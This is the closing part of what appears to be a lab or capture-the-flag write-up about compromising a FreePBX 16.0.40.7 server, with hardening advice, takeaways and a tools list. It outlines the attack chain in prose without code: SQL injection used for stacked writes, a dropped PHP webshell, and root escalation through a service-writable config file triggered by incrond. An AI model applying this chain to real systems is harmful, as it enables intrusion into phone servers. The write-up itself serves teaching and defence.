- Audit `incrond` and cron rules that run as root for what paths they watch, and make sure those paths, and anything the triggered script reads, aren't writable by the accounts that can trigger them.
- Don't expose exact software version strings (footer text, cache-busting query parameters) to unauthenticated visitors where you can avoid it. That's what made the CVE lookup trivial here.
- The FreePBX config files leaked AMP DB credentials, Asterisk Manager credentials, ARI credentials and a PHP console password in plaintext, readable by the `asterisk` account. Secrets like these belong in a permission-restricted file or a secrets manager.

## Takeaways

- Fingerprinting to the exact patch version is the whole game on a box like this. "It's FreePBX" isn't actionable; "FreePBX 16.0.40.7" maps to a specific CVE with a specific fixed-version boundary.
- A public PoC's SQL schema guesses aren't ground truth. The real `ampusers` and `cron_jobs` column lists had to be enumerated live through the same injection before either stacked write would work.
- Two writeups of the same box disagreed about the privesc. Both candidate paths pointed at real, root-executed scripts, but only one of the files they depend on (`/etc/dahdi/init.conf`) existed; the other (`freepbx_ha`) didn't. Checking both live was the only way to know.
- A timing estimate from a reference ("cron fires within about 60 seconds") being wrong (actual: about 135) isn't evidence the technique is broken. Wait longer before concluding a correct primitive has failed.
- The real privesc had nothing to do with a named CVE, a kernel exploit or memory corruption. It was an ownership mistake (a config file, sourced by a root process, writable by a service account) combined with a filesystem-event watcher that let a low-privileged user trigger that root process on demand.

## Tools Used

- `nmap`
- `curl`
- FreePBX 16.0.40.7 (target application)
- MySQL/MariaDB error-based injection (manual, via `curl`)
- A PHP one-line webshell (self-written, dropped through the RCE primitive)
- `mysql` CLI (cleanup)

<%= render("../../_partials/post-footer.html", { url, title, tags, prevPost, nextPost }) %>
